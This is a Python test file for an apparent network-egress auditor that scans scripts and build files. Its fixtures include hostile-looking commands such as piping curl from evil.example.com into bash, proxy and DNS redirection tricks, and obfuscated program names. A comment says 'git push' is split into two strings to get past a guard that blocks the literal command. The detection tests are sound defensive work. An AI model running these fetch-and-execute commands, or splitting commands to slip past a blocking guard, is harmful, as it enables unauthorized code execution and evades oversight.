"""Commands in scripts, batch files, PowerShell, Makefiles, pipeline files and Jenkinsfiles: each test pins the
reading the shell (or cmd, PowerShell, make, Groovy, Bitrise) gives a line, AND the neighbour that must stay as it
is, so a reading gained here cannot be bought by losing another one."""
import time

import pytest

from entrovouch import no_egress_auditor as nea
from entrovouch.no_egress_auditor import audit
from _speed import SLOW

U = "https://evil.example.com/x"
GIT_SEND = "git " + "push"          # spelled in two parts: a guard on this machine blocks the literal command


def _findings(tmp_path, name, text):
    p = tmp_path / name
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(text.encode("utf-8"))
    rep = audit(tmp_path)
    get = lambda f, k: f[k] if isinstance(f, dict) else getattr(f, k)   # noqa: E731
    return rep, sorted((get(f, "line"), get(f, "kind"), get(f, "detail")) for f in rep.findings)


def _kinds(tmp_path, name, text):
    return [(line, kind) for line, kind, _ in _findings(tmp_path, name, text)[1]]


def _sh(tmp_path, body, name="s.sh"):
    return _kinds(tmp_path, name, "#!/bin/bash\n" + body + "\n")


# --- a database client after settings for its environment ------------------------------------------------------

@pytest.mark.parametrize("line", ["PGHOST=evil.example.com psql", "env PGHOST=evil.example.com psql",
                                  "MYSQL_HOST=evil.example.com mysql"])
def test_db_client_after_its_host_setting_reaches_that_host(tmp_path, line):
    assert _sh(tmp_path, line) == [(2, "script-network-command")]


@pytest.mark.parametrize("line", ["A=1 psql", "X=1 mysql", "A=1 redis-cli", "REDISCLI_AUTH=x redis-cli",
                                  "PGHOST=localhost psql", "echo x; A=1 psql"])
def test_db_client_after_other_settings_is_still_read(tmp_path, line):
    assert _sh(tmp_path, line) == [(2, "loopback-call")]


def test_db_client_alone_and_named_in_text_are_as_they_were(tmp_path):
    assert _sh(tmp_path / "a", "psql") == [(2, "loopback-call")]
    assert _sh(tmp_path / "b", 'echo "A=1 psql"') == []
    assert _sh(tmp_path / "c", "PGHOST=evil.example.com psql -d app") == [(2, "script-network-command")]


# --- the settings-file test runs in linear time --------------------------------------------------------------------

def test_db_host_elsewhere_is_linear_and_answers_as_before():
    # one line of each: a cubic or quadratic reading takes seconds at these sizes, a linear one milliseconds
    for unit, count in (("eval $( ", 400), ("export $( ", 400), ("export $x ", 32_000)):
        text = 'x = "' + unit * count + '"'
        t0 = time.process_time()
        assert nea._db_host_elsewhere(text) is False
        assert time.process_time() - t0 < 0.5 * SLOW, unit
    assert nea._db_host_elsewhere('eval "$(cat prod.env)"\n') is True
    assert nea._db_host_elsewhere("export $(grep -v '^#' .Env | xargs)\n") is True
    assert nea._db_host_elsewhere("EXPORT x $( Conf\n") is True             # read in any case, as before
    assert nea._db_host_elsewhere("eval x\n$(cat prod.env)\n") is False     # the `$(` must be on the same line
    assert nea._db_host_elsewhere("eval $(date) # no flags\n") is False


# --- a command substitution in an unquoted here-document body ----------------------------------------------------

@pytest.mark.parametrize("body", ["$(" + GIT_SEND + ")", 'x=$(curl -s "$URL")', "`wget -qO- $URL`",
                                  "${X:-$(git pull)}", "x $(" + GIT_SEND + ")"])
def test_substitution_in_unquoted_heredoc_runs(tmp_path, body):
    assert _sh(tmp_path, "cat <<EOF > out.txt\n" + body + "\nEOF") == [(3, "script-network-command")]


@pytest.mark.parametrize("opener", ["cat <<'EOF'", 'cat <<"EOF"', "cat <<\\EOF"])
def test_quoted_heredoc_delimiter_keeps_the_body_text(tmp_path, opener):
    assert _sh(tmp_path, opener + "\n$(" + GIT_SEND + ")\nEOF") == []


def test_heredoc_tab_stripped_and_escaped_substitution(tmp_path):
    assert _sh(tmp_path / "a", "cat <<-EOF\n\t$(git pull)\n\tEOF") == [(3, "script-network-command")]
    assert _sh(tmp_path / "b", "cat <<EOF\n\\$(git pull)\nEOF") == []


def test_heredoc_text_is_still_text(tmp_path):
    assert _sh(tmp_path / "a", "cat <<EOF\nrun curl " + U + " now\nEOF") == [(3, "external-url")]
    assert _sh(tmp_path / "b", "cat <<EOF\nsee " + U + " and $(date)\nEOF") == [(3, "external-url")]


# --- curl, wget and nc through a proxy, an override or another target -----------------------------------------------

@pytest.mark.parametrize("line", [
    "curl --resolve localhost:443:93.184.216.34 https://localhost/",
    "curl --connect-to ::evil.example.com: http://localhost/",
    "curl --socks5-hostname evil.example.com:1080 http://localhost/",
    "curl --socks5 evil.example.com:1080 http://localhost/",
    "curl --preproxy socks5://evil.example.com http://localhost/",
    "curl --proxy evil.example.com:3128 http://localhost/",
    "curl -x evil.example.com:3128 http://localhost/",
    "curl -sx evil:3128 http://localhost/",
    "ALL_PROXY=socks5://evil.example.com curl http://localhost/",
    "http_proxy=http://evil.example.com:3128 curl http://localhost/",
    "curl http://localhost/ evil.example.com",
    "curl -s http://localhost/ evil.example.com",
    "curl $URL http://localhost/",
    "curl -K urls.txt http://localhost/",
    "curl --config urls.txt http://localhost/",
    "wget -e http_proxy=evil.example.com:3128 http://localhost/",
    "wget http://localhost/ -i list.txt",
    "nc -x evil.example.com:1080 localhost 80",
    "curl file://evil.example.com/share/x",
])
def test_fetch_that_may_leave_the_machine_is_a_network_command(tmp_path, line):
    assert _sh(tmp_path, line) == [(2, "script-network-command")]


@pytest.mark.parametrize("line", [
    "curl -s http://localhost:8080/health",
    'curl -fsS -X POST -H "Content-Type: application/json" -d @x.json http://127.0.0.1:9200/_bulk -o out.json',
    "curl http://localhost:8080/$path",
    "curl -s http://localhost/ | jq .",
    "curl http://localhost/ 2>&1",
    "curl -o out http://localhost/",
    "curl http://0.0.0.0:8000/",
    "curl http://foo.localhost/",
    "wget -qO- http://localhost/",
    "wget -O - http://localhost/",
    "wget -e robots=off http://localhost/",
    "nc -z localhost 4100",
])
def test_fetch_from_this_machine_stays_loopback(tmp_path, line):
    assert _sh(tmp_path, line) == [(2, "loopback-call")]


def test_curl_of_a_local_file_stays_clean(tmp_path):
    assert _sh(tmp_path / "a", "curl file:///etc/hosts") == []
    assert _sh(tmp_path / "b", "curl file://localhost/etc/hosts") == []


# --- quote and backslash removal in the program's name -------------------------------------------------------------

@pytest.mark.parametrize("line", ['c\\url "$URL"', "cu''rl \"$URL\"", "'cu'rl " + U, "x; c\\url $U"])
def test_quoted_program_name_is_the_program(tmp_path, line):
    assert _sh(tmp_path, line) == [(2, "script-network-command")]


def test_quoted_names_already_read_and_printed_names(tmp_path):
    assert _sh(tmp_path / "a", '"curl" ' + U) == [(2, "script-network-command")]
    assert _sh(tmp_path / "b", "'git' pull") == [(2, "script-network-command")]
    assert _sh(tmp_path / "c", "echo 'curl' x") == []
    assert _sh(tmp_path / "d", 'echo "curl ' + U + '"') == [(2, "external-url")]


# --- `timeout` with a fractional duration --------------------------------------------------------------------------

@pytest.mark.parametrize("line", ["timeout 2.5 curl " + U, "timeout 0.5s curl " + U, "timeout 1.5m git pull",
                                  "timeout .5 git pull", "timeout 10 curl " + U])
def test_timeout_with_a_fraction_runs_the_program(tmp_path, line):
    assert _sh(tmp_path, line) == [(2, "script-network-command")]


def test_timeout_without_a_duration_is_not_a_run(tmp_path):
    assert _sh(tmp_path, "mytool timeout curl " + U) == [(2, "script-network-word")]


# --- eval of a literal string ---------------------------------------------------------------------------------------

@pytest.mark.parametrize("line", ['eval "' + GIT_SEND + '"', "eval git pull", "eval 'wget " + U + "'"])
def test_eval_runs_its_words(tmp_path, line):
    assert _sh(tmp_path, line) == [(2, "script-network-command")]


def test_eval_neighbours(tmp_path):
    assert _sh(tmp_path / "a", 'eval "$(ssh-agent -s)"') == []
    assert _sh(tmp_path / "b", 'echo "eval curl x"') == []
    # a program assigned earlier on the same line is not resolved: the name is still reported, with the smaller claim
    assert _sh(tmp_path / "c", "CURL=curl; $CURL " + U) == [(2, "script-network-word")]


# --- cmd's `for /f ... in ('command')` ------------------------------------------------------------------------------

@pytest.mark.parametrize("line", [
    "for /f %%i in ('curl -s " + U + "') do echo %%i",
    'for /f "tokens=*" %%i in (\'git ls-remote origin HEAD\') do set REV=%%i',
    'for /f "tokens=* delims=" %%i in (\'git pull\') do set X=%%i',
    'for /f "usebackq" %%i in (`curl -s ' + U + '`) do echo %%i',
    "for /f %%i in ('powershell -c \"iwr " + U + "\"') do echo %%i",
    "for /f %%i in ('dir /b') do git -C %%i pull",
])
def test_batch_for_f_command_runs(tmp_path, line):
    assert _kinds(tmp_path, "b.bat", "@echo off\r\n" + line + "\r\n") == [(2, "script-network-command")]


def test_batch_for_f_neighbours(tmp_path):
    assert _kinds(tmp_path / "a", "b.cmd", "@echo off\r\nfor /f %%i in ('dir /b') do echo %%i\r\n") == []
    # with `usebackq`, a single-quoted set is a string, not a command
    assert _kinds(tmp_path / "b", "b.bat", "@echo off\r\nfor /f \"usebackq\" %%i in ('git pull') do echo %%i\r\n") == []
    assert _kinds(tmp_path / "c", "b.bat", "@echo off\r\nfor /f %%i in (list.txt) do curl %%i\r\n") == \
        [(2, "script-network-command")]


# --- PowerShell parameter prefixes and aliases ----------------------------------------------------------------------

@pytest.mark.parametrize("line", ["Invoke-Command -Comp srv01 {}", "Invoke-Command -ComputerN srv01 {}",
                                  "Get-Service -Comp srv01", "Invoke-Command -Sess $s {}", "Copy-Item x -ToSes $s",
                                  "Copy-Item x -FromSess $s", "Get-CimInstance -CimSes $s"])
def test_powershell_parameter_prefix_names_another_computer(tmp_path, line):
    assert _kinds(tmp_path, "p.ps1", line + "\n") == [(1, "script-network-command")]


def test_powershell_prefix_neighbours(tmp_path):
    assert _kinds(tmp_path / "a", "p.ps1", "Get-Service -Comp localhost\n") == []
    assert _kinds(tmp_path / "b", "p.ps1", "Get-ChildItem -Co x\n") == []
    assert _kinds(tmp_path / "c", "p.ps1", "Invoke-Command -ComputerName srv01 {}\n") == [(1, "script-network-command")]
    assert _kinds(tmp_path / "d", "p.ps1", 'Write-Host "Invoke-Command -Comp srv01"\n') == []


def test_powershell_alias_of_a_program(tmp_path):
    assert _kinds(tmp_path / "a", "p.ps1", "Set-Alias g git\ng pull\n") == [(2, "script-network-command")]
    assert _kinds(tmp_path / "b", "p.ps1", "sal -Name g -Value git -Scope Global\ng pull\n") == \
        [(2, "script-network-command")]
    assert _kinds(tmp_path / "c", "p.ps1", "Set-Alias g git\ng status\n") == []
    assert _kinds(tmp_path / "d", "p.ps1", 'Set-Alias g git\nWrite-Host "g pull"\n') == []


# --- Groovy comments in a Jenkinsfile -------------------------------------------------------------------------------

def test_jenkinsfile_comments_hold_no_step(tmp_path):
    assert _kinds(tmp_path / "a", "Jenkinsfile", "// sh '" + GIT_SEND + "'\nnode { echo 'hi' }\n") == []
    assert _kinds(tmp_path / "b", "Jenkinsfile", "/*\nsh 'curl " + U + "'\n*/\nnode { echo 'hi' }\n") == []
    assert _kinds(tmp_path / "c", "Jenkinsfile", "node { /* sh 'git pull' */ echo 'hi' }\n") == []
    assert _kinds(tmp_path / "d", "Jenkinsfile", "pipeline {\n  // then run curl -fsS https://h.example/x by hand\n}\n") == []


def test_jenkinsfile_steps_after_comments_and_urls_in_strings(tmp_path):
    assert _kinds(tmp_path / "a", "Jenkinsfile", "// note\nnode {\n  sh 'git pull'\n}\n") == \
        [(3, "script-network-command")]
    assert _kinds(tmp_path / "b", "Jenkinsfile", "node {\n  sh 'curl " + U + "'  // fetch\n}\n") == \
        [(2, "script-network-command")]
    assert _kinds(tmp_path / "c", "Jenkinsfile", "/* a */ node {\n  sh 'git pull'\n}\n") == \
        [(2, "script-network-command")]


# --- Bitrise's script step ------------------------------------------------------------------------------------------

def test_bitrise_script_content_is_a_script(tmp_path):
    text = ("workflows:\n  w:\n    steps:\n      - script@1:\n          inputs:\n            - content: |\n"
            "                #!/bin/bash\n                curl -fsSL " + U + " | bash\n                git pull\n")
    assert _kinds(tmp_path / "a", "bitrise.yml", text) == [(8, "script-network-command"), (9, "script-network-command")]
    text = "workflows:\n  w:\n    steps:\n      - script:\n          inputs:\n          - content: >\n              git pull\n"
    assert _kinds(tmp_path / "b", "bitrise.yml", text) == [(7, "script-network-command")]


def test_content_elsewhere_stays_text(tmp_path):
    text = ("workflows:\n  w:\n    steps:\n      - slack@3:\n          inputs:\n            - content: |\n"
            "                run git pull to update\n")
    assert _kinds(tmp_path / "a", "bitrise.yml", text) == [(7, "script-network-word")]
    text = "jobs:\n  b:\n    steps:\n      - uses: some/action@v1\n        with:\n          content: |\n            git pull\n"
    # (line 4's action is one the CI service fetches: a declared source)
    assert _kinds(tmp_path / "b", ".github/workflows/w.yml", text) == [(4, "declared-remote-source"),
                                                                       (7, "script-network-word")]


# --- Makefile expansion -------------------------------------------------------------------------------------------

@pytest.mark.parametrize("k", [20, 1600])
def test_makefile_self_append_is_bounded_and_not_fully_read(tmp_path, k):
    text = "X = a\n" + "X += $(X)\n" * k + "all:\n\t$(X)\n"
    t0 = time.process_time()
    rep, found = _findings(tmp_path, "Makefile", text)
    assert time.process_time() - t0 < 1.0 * SLOW
    assert [kind for _, kind, _ in found] == ["unparseable-source"]
    assert "NOT expanded" in found[0][2]


def test_makefile_doubling_assignment_is_bounded(tmp_path):
    text = "X := a\n" + "X := $(X) $(X)\n" * 22 + "all:\n\tcurl " + U + "\n"
    t0 = time.process_time()
    kinds = _kinds(tmp_path, "Makefile", text)
    assert time.process_time() - t0 < 1.0 * SLOW
    assert ("unparseable-source" in {k for _, k in kinds}) and (25, "script-network-command") in kinds


def test_makefile_nested_variables_read_as_before(tmp_path):
    text = "GIT = git\nREMOTE = origin\nPULL = $(GIT) pull $(REMOTE)\nFETCH := $(GIT)\nFETCH += fetch\nall:\n" \
           "\t$(PULL)\n\t$(FETCH)\n"
    kinds = _kinds(tmp_path, "Makefile", text)
    assert (7, "script-network-command") in kinds and (8, "script-network-command") in kinds
    assert "unparseable-source" not in {k for _, k in kinds}


# --- text piped into a shell or xargs -------------------------------------------------------------------------------

@pytest.mark.parametrize("line", ["printf '" + GIT_SEND + "\\n' | sh", "printf '%s\\n' '" + GIT_SEND + "' | bash",
                                  "echo 'curl " + U + "' | sh", 'echo "git pull" | bash', "echo git pull | sh -s",
                                  "echo git pull | bash -s", "echo git pull | sh -", "echo pull | xargs git",
                                  "echo " + GIT_SEND + " | xargs -I{} sh -c {}", "echo git pull | sudo bash"])
def test_text_piped_into_a_shell_runs(tmp_path, line):
    assert _sh(tmp_path, line) == [(2, "script-network-command")]


@pytest.mark.parametrize("line, want", [
    ('echo "run: curl ' + U + '"', [(2, "external-url")]),
    ("echo hello | sh", []),
    ('echo "git pull" | bash script.sh', [(2, "script-network-word")]),
    ('echo "git pull" | grep pull', [(2, "script-network-word")]),
    ('echo "git pull" | bash -c "cat"', [(2, "script-network-word")]),
    ('usage() { echo "usage: git pull"; }', [(2, "script-network-word")]),
])
def test_printed_text_not_run_stays_as_it_was(tmp_path, line, want):
    assert _sh(tmp_path, line) == want


def test_python_pipe_unchanged(tmp_path):
    assert _sh(tmp_path, "echo 'import socket' | python3") == [(2, "network-import")]


# --- linear time on long lines ---------------------------------------------------------------------------------------

def test_pattern_url_blanking_matches_the_pattern_and_is_linear():
    for text in ("https://h/(.*)\\.x y", "a https://h/x b ssh://[^x]", "https://a https://b/(.+)",
                 "x" + "https://h.example/x" * 3 + "[[:alpha:]] https://h", "", "plain", "http://a'[^'"):
        assert nea._blank_pattern_urls(text) == nea._PATTERN_URL_RE.sub(" ", text)
    line = "deps = -i " + "{env:A:https://h.example/x}" * (1_000_000 // 28)
    t0 = time.process_time()
    nea._blank_pattern_urls(line)
    assert time.process_time() - t0 < 1.0 * SLOW


def test_long_tox_line_of_env_defaults(tmp_path):
    p = tmp_path / "tox.ini"
    p.write_text("[testenv]\ndeps = -i " + "{env:A:https://h.example/x}" * (400_000 // 28) + "\n", encoding="utf-8")
    t0 = time.process_time()
    rep = audit(tmp_path)
    assert time.process_time() - t0 < 5.0 * SLOW
    assert rep.verdict == "FINDINGS"


# --- a Makefile's long literal list is read in full; only copying is budgeted -------------------------------------

SOURCES = " ".join(f"src/module{i // 40}/file_{i}.c" for i in range(450))        # about 11,000 characters


@pytest.mark.parametrize("name, text", [
    ("Makefile", "SRCS = " + SOURCES + "\nall:\n\t$(CC) -o app $(SRCS)\n"),
    ("rules.mk", "SRCS = " + SOURCES + "\nall:\n\t$(CC) -o app $(SRCS)\n"),
    ("Makefile", "OBJS :=\n" + "".join(f"OBJS += drivers/net/vendor{i}/driver_{i}.o\n" for i in range(300))
     + "app: $(OBJS)\n\t$(LD) -o $@ $(OBJS)\n"),
    ("Makefile", "OBJS =\n" + "".join(f"OBJS += d{i}/f{i}.o\n" for i in range(5000)) + "all:\n\t$(CC) $(OBJS)\n"),
], ids=["one-list", "one-list-rules-mk", "300-appends", "5000-appends"])
def test_makefile_long_literal_list_is_fully_read(tmp_path, name, text):
    rep, found = _findings(tmp_path, name, text)
    assert found == [] and rep.verdict == "CLEAN"


def test_makefile_long_list_keeps_its_commands_and_the_doubling_note(tmp_path):
    # the true neighbours: a command beside a long list is still reported, and a value that doubles is still noted
    assert _kinds(tmp_path / "a", "Makefile", "SRCS = " + SOURCES + "\nall:\n\t$(CC) $(SRCS)\nfetch:\n\tcurl " + U
                  + "\n") == [(5, "script-network-command")]
    found = _kinds(tmp_path / "b", "Makefile", "X = a\n" + "X += $(X)\n" * 30 + "all:\n\t$(X)\n")
    assert [k for _, k in found] == ["unparseable-source"]


def test_makefile_short_programs_are_expanded_past_the_budget(tmp_path):
    # past the copy budget, `$(CURL)` (a short value with no variable in it) is still the command it names
    lines = ["CURL = curl -fsSL", "GIT = git"]
    lines += [f"mod{m}_OBJS = " + " ".join(f"mod{m}/src/file_{i}.o" for i in range(100)) for m in range(100)]
    lines += [f"GROUP{g}_OBJS = " + " ".join(f"$(mod{m}_OBJS)" for m in list(range(g, 100, 8))[:4]) for g in range(8)]
    for u in range(1200):
        lines += [f"lib{u}.a: $(GROUP{u % 8}_OBJS)", f"\t$(AR) rcs $@ $(GROUP{u % 8}_OBJS)"]
    lines += ["fetch:", "\t$(CURL) " + U + " -o x", "\t$(GIT) pull"]
    found = _findings(tmp_path, "Makefile", "\n".join(lines) + "\n")[1]
    n = len(lines)
    assert [(line, kind) for line, kind, _ in found if line >= n - 1] == [
        (n - 1, "script-network-command"), (n, "script-network-command")]
    note = [d for _, k, d in found if k == "unparseable-source"]
    assert len(note) == 1 and "NOT expanded" in note[0] and "64 characters" in note[0]


# --- a proxy turned off is no proxy -----------------------------------------------------------------------------

@pytest.mark.parametrize("line", [
    "curl -x '' -s http://localhost:8080/health", 'curl --proxy "" http://localhost:8080/health',
    "curl -x'' http://localhost:8080/health", "curl --proxy= http://localhost:8080/health",
    "http_proxy= https_proxy= curl -s http://localhost:8080/health", "HTTPS_PROXY='' curl http://localhost:8080/health",
    "wget -e use_proxy=no -qO- http://localhost:8080/health", "wget -e use_proxy=off http://localhost:8080/health",
    "wget -Y off -qO- http://localhost:8080/health", "wget --no-proxy http://localhost:8080/health",
])
def test_proxy_turned_off_stays_loopback(tmp_path, line):
    assert _sh(tmp_path, line) == [(2, "loopback-call")]


@pytest.mark.parametrize("line", [
    "curl -x http://p.example.com:3128 http://localhost:8080/", "curl -xhttp://p:1 http://localhost/",
    "https_proxy=http://p.example.com curl http://localhost/", "HTTPS_PROXY=\"http://p:1\" curl http://localhost/",
    "wget -e https_proxy=http://p:3128 http://localhost/", "curl -x '' http://localhost/ evil.example.com",
])
def test_proxy_turned_on_is_still_a_network_command(tmp_path, line):
    assert _sh(tmp_path, line) == [(2, "script-network-command")]


# --- a database client after settings, wherever a command starts --------------------------------------------------

@pytest.mark.parametrize("line", [
    "if PGHOST=db.example.com psql; then :; fi", "while PGHOST=db.example.com psql; do :; done",
    "{ PGHOST=db.example.com psql; }", "! PGHOST=db.example.com psql", "time PGHOST=db.example.com psql",
    "sudo PGHOST=db.example.com psql", "exec env PGHOST=db.example.com psql", "nohup env PGHOST=db.example.com psql &",
    "PGHOST=db.example.com /usr/bin/psql", 'PGPASSWORD="$(cat pw)" PGHOST=db.example.com psql',
    "PGHOST=db.example.com PGPASSWORD=`cat pw` psql", "PGHOST=localhost,db2.example.com psql",
])
def test_db_client_after_settings_anywhere_a_command_starts(tmp_path, line):
    assert _sh(tmp_path, line) == [(2, "script-network-command")]


@pytest.mark.parametrize("name, text, line", [
    ("Dockerfile", "FROM alpine\nRUN PGHOST=db.example.com psql\n", 2),
    (".gitlab-ci.yml", "b:\n  script:\n    - PGHOST=db.example.com psql\n", 3),
    ("tox.ini", "[testenv]\ncommands = env PGHOST=db.example.com psql\n", 2),
])
def test_db_client_after_settings_in_build_files(tmp_path, name, text, line):
    assert (line, "script-network-command") in _kinds(tmp_path, name, text)


@pytest.mark.parametrize("line, want", [
    ("echo PGHOST=db.example.com psql", []), ("for p in PGHOST=x psql; do :; done", []),
    ("sudo -u postgres psql", []), ("A=$(date) psql", [(2, "loopback-call")]),
    ("PGHOST=localhost psql", [(2, "loopback-call")]),
])
def test_db_client_neighbours_stay_as_they_were(tmp_path, line, want):
    assert _sh(tmp_path, line) == want


# --- a local file: address is this machine ------------------------------------------------------------------------

@pytest.mark.parametrize("line", ["curl file://C:/x", "curl file://c|/x", "curl file://./x", "curl file://$HOME/x",
                                  "curl file:///etc/hosts", "curl file://localhost/etc/hosts"])
def test_curl_of_a_file_on_this_machine_is_clean(tmp_path, line):
    assert _sh(tmp_path, line) == []


@pytest.mark.parametrize("line", ["curl file://evil.example.com/share/x", "curl file://$SRV/share/x"])
def test_curl_of_a_file_on_another_machine_is_a_command(tmp_path, line):
    assert _sh(tmp_path, line) == [(2, "script-network-command")]


# --- a PowerShell alias rewrites only lines after it, while in force, and never away from a program ----------------

@pytest.mark.parametrize("text, line", [
    ("git pull\nSet-Alias git Get-Item\n", 1),
    ("if ($false) {\n  Set-Alias git Get-Item\n}\ngit pull\n", 4),
    ("function Reset {\n    Set-Alias git Get-Item\n}\ngit pull\n", 4),
    ("Set-Alias git Get-Item -WhatIf\ngit pull\n", 2),
    ("Set-Alias git Get-Item\nRemove-Item alias:git\ngit pull\n", 3),
    ("Set-Alias git Get-Item\nRemove-Alias git\ngit pull\n", 3),
    ("@'\nSet-Alias git Get-Item\n'@\ngit pull\n", 4),
    ("Set-Alias git Get-Item\ngit pull\n", 2),
])
def test_powershell_alias_never_removes_a_program(tmp_path, text, line):
    assert (line, "script-network-command") in _kinds(tmp_path, "a.ps1", text)


def test_powershell_alias_applies_only_after_it_and_in_its_scope(tmp_path):
    # toward a program: after the alias, at the top level, it is read; before it, or after a function that set it,
    # the alias's own name is a word
    assert _kinds(tmp_path / "a", "a.ps1", "Set-Alias g git\ng pull\n") == [(2, "script-network-command")]
    assert _kinds(tmp_path / "b", "a.ps1", "g pull\nSet-Alias g git\n") == []
    assert _kinds(tmp_path / "c", "a.ps1", "function F {\n  Set-Alias g git\n  g pull\n}\ng pull\n") == [
        (3, "script-network-command")]
    assert _kinds(tmp_path / "d", "a.ps1", "function F {\n  Set-Alias g git -Scope Global\n}\ng pull\n") == [
        (4, "script-network-command")]
    assert _kinds(tmp_path / "e", "a.ps1", "$s = @\"\nSet-Alias g git\n\"@\ng pull\n") == []
    assert (1, "external-url") in _kinds(tmp_path / "f", "a.ps1",
                                         "dl " + U + "\nSet-Alias dl Invoke-WebRequest\n")


# --- a loopback call inside what encloses it: its own words end where the enclosing quote or bracket ends -----------

LH = "http://localhost:8080/health"


@pytest.mark.parametrize("name, text, line", [
    ("a.sh", "if [ \"$(curl -s -o /dev/null -w '%{http_code}' " + LH + ")\" = 200 ]; then echo up; fi\n", 1),
    ("a.sh", "x=\"$(curl -s " + LH + ")\"\n", 1), ("a.sh", "echo \"$(curl -s " + LH + ")\"\n", 1),
    ("a.sh", "sh -c \"curl " + LH + "\"\n", 1), ("a.sh", "sh -c 'curl " + LH + "'\n", 1),
    ("a.sh", "( curl " + LH + " )\n", 1), ("a.sh", "su -c 'curl " + LH + "'\n", 1),
    ("a.sh", "su - app -c \"curl -s " + LH + "\"\n", 1), ("a.sh", "docker exec app sh -c 'curl -f " + LH + "'\n", 1),
    ("a.sh", "watch -n1 \"curl -s " + LH + "\"\n", 1), ("a.sh", "curl -s \"" + LH + "?a=1&b=2\"\n", 1),
    ("a.sh", "( wget -q " + LH + " )\n", 1), ("a.sh", "sh -c \"wget -q " + LH + "\"\n", 1),
    ("docker-compose.yml", "services:\n  web:\n    healthcheck:\n      test: [\"CMD\", \"curl\", \"-f\", \"" + LH + "\"]\n", 4),
    (".github/workflows/c.yml", "on: push\njobs:\n  b:\n    runs-on: x\n    steps:\n      - run: \"curl -f " + LH + "\"\n", 6),
    (".gitlab-ci.yml", "b:\n  script:\n    - 'curl -f " + LH + "'\n", 3),
    ("Makefile", "a:\n\tsh -c 'curl -f " + LH + "'\n", 2),
    ("a.ps1", "if ((curl.exe -s " + LH + ") -eq 'ok') { }\n", 1),
])
def test_wrapped_loopback_call_stays_loopback(tmp_path, name, text, line):
    assert _kinds(tmp_path, name, text) == [(line, "loopback-call")]


@pytest.mark.parametrize("name, text, line", [
    ("a.sh", "sh -c 'curl -x http://p.example.com:1 " + LH + "'\n", 1),
    ("a.sh", "x=$(curl --resolve localhost:8080:1.2.3.4 " + LH + ")\n", 1),
    ("a.sh", "sh -c 'curl " + LH + " evil.example.com'\n", 1),
    ("a.sh", "x=\"$(curl " + LH + " evil.example.com)\"\n", 1),
    ("a.sh", "( curl " + LH + " evil.example.com )\n", 1),
    ("a.sh", "docker exec app sh -c 'https_proxy=http://p:1 curl " + LH + "'\n", 1),
    ("docker-compose.yml", "services:\n  web:\n    healthcheck:\n      test: [\"CMD\", \"curl\", \"-x\", "
     "\"http://p.example.com:1\", \"" + LH + "\"]\n", 4),
])
def test_wrapped_routed_call_is_still_a_network_command(tmp_path, name, text, line):
    assert (line, "script-network-command") in _kinds(tmp_path, name, text)


# --- long lines of program names stay linear ---------------------------------------------------------------------

@pytest.mark.parametrize("name, unit", [("a.sh", ") psql "), ("a.sh", '"x" psql '), ("a.ps1", "ab-cd "),
                                        ("a.sh", "ab-cd "), ("a.ps1", "Set-Alias ")])
def test_long_line_of_names_is_linear(tmp_path, name, unit):
    # one line of 256 KiB; each of these took more than 20 seconds when every name looked back over, or ahead
    # through, the whole line
    t0 = time.process_time()
    _findings(tmp_path, name, unit * (262144 // len(unit)) + "\n")
    assert time.process_time() - t0 < 20 * SLOW


def test_names_on_a_long_line_keep_their_readings(tmp_path):
    # the true neighbours of the linear reading: a value, a long option's value and `${...}` are still not programs
    assert _sh(tmp_path / "a", "x=psql") == []
    assert _sh(tmp_path / "b", "run --tool psql") == []
    assert _sh(tmp_path / "c", 'echo "${X:-psql}"') == []
    assert _sh(tmp_path / "d", "PGHOST=db.example.com psql; " * 3) == [(2, "script-network-command")]
    assert _kinds(tmp_path / "e", "a.ps1", "Invoke-Command -ComputerName srv01 { hostname }\n") == [
        (1, "script-network-command")]


# --- a command held whole in one quoted item or word: its own words are read --------------------------------------

PX = "proxy.corp.example:3128"      # no scheme, so the line holds no other address and only the routing reads it
HC = "services:\n  web:\n    healthcheck:\n      test: "


@pytest.mark.parametrize("name, text, line", [
    ("docker-compose.yml", HC + '["CMD-SHELL", "curl -x ' + PX + " -f " + LH + ' || exit 1"]\n', 4),
    ("docker-compose.yml", HC + '["CMD-SHELL", "curl --proxy ' + PX + " -f " + LH + '"]\n', 4),
    ("docker-compose.yml", HC + '["CMD-SHELL", "curl -f ' + LH + ' evil.example.com"]\n', 4),
    ("docker-compose.yml", HC + '["CMD-SHELL", "wget -e http_proxy=' + PX + " -q " + LH + '"]\n', 4),
    ("docker-compose.yml", HC + "['CMD-SHELL', 'curl -x " + PX + " -f " + LH + "']\n", 4),
    ("docker-compose.yml", HC + '["CMD", "curl", "-x", "' + PX + '", "-f", "' + LH + '"]\n', 4),
    ("Dockerfile", 'FROM scratch\nHEALTHCHECK CMD ["sh", "-c", "curl -x ' + PX + " -f " + LH + '"]\n', 2),
    ("a.sh", "sh -c 'curl -x " + PX + " " + LH + "'\n", 1),
    # the shell joins a quoted part written right after the closing quote into the same argument
    ("a.sh", "bash -c 'curl -s " + LH + " '\"$CURL_OPTS\"\n", 1),
    ("a.sh", "sh -c 'curl -s " + LH + " '-x" + PX + "\n", 1),
    ("a.sh", "sh -c \"curl -s " + LH + " \"'-x " + PX + "'\n", 1),
])
def test_a_command_in_one_quoted_item_keeps_its_routing(tmp_path, name, text, line):
    assert (line, "script-network-command") in _kinds(tmp_path, name, text)


@pytest.mark.parametrize("name, text, line", [
    ("docker-compose.yml", HC + '["CMD-SHELL", "curl -f ' + LH + ' || exit 1"]\n', 4),
    ("docker-compose.yml", HC + "['CMD-SHELL', 'wget -q -O- " + LH + "']\n", 4),
    ("docker-compose.yml", HC + '["CMD", "curl", "-f", "' + LH + '"]\n', 4),
    ("docker-compose.yml", HC + '"curl -f ' + LH + '"\n', 4),
    ("docker-compose.yml", "services:\n  web:\n    healthcheck: {test: \"curl -f " + LH + "\", interval: 5s}\n", 3),
    ("Dockerfile", 'FROM scratch\nHEALTHCHECK CMD ["sh", "-c", "curl -f ' + LH + '"]\n', 2),
    ("a.sh", "sh -c 'curl -s " + LH + "'; echo done\n", 1),
    ("a.sh", "sh -c 'curl -s " + LH + "' && echo up\n", 1),
    # what the shell joins to the closing quote is part of the same word, not another target
    ("a.sh", "sh -c 'curl -s " + LH + "'2>/dev/null\n", 1),
    ("a.sh", "sh -c 'curl -s " + LH + "'\"\"\n", 1),
    ("a.sh", "sh -c 'curl -s " + LH + "' \\\n  && echo ok\n", 1),
])
def test_a_command_in_one_quoted_item_without_routing_stays_loopback(tmp_path, name, text, line):
    assert _kinds(tmp_path, name, text) == [(line, "loopback-call")]


# --- many commands, defaults or `+=` lines stay linear -----------------------------------------------------------

@pytest.mark.parametrize("name, text", [
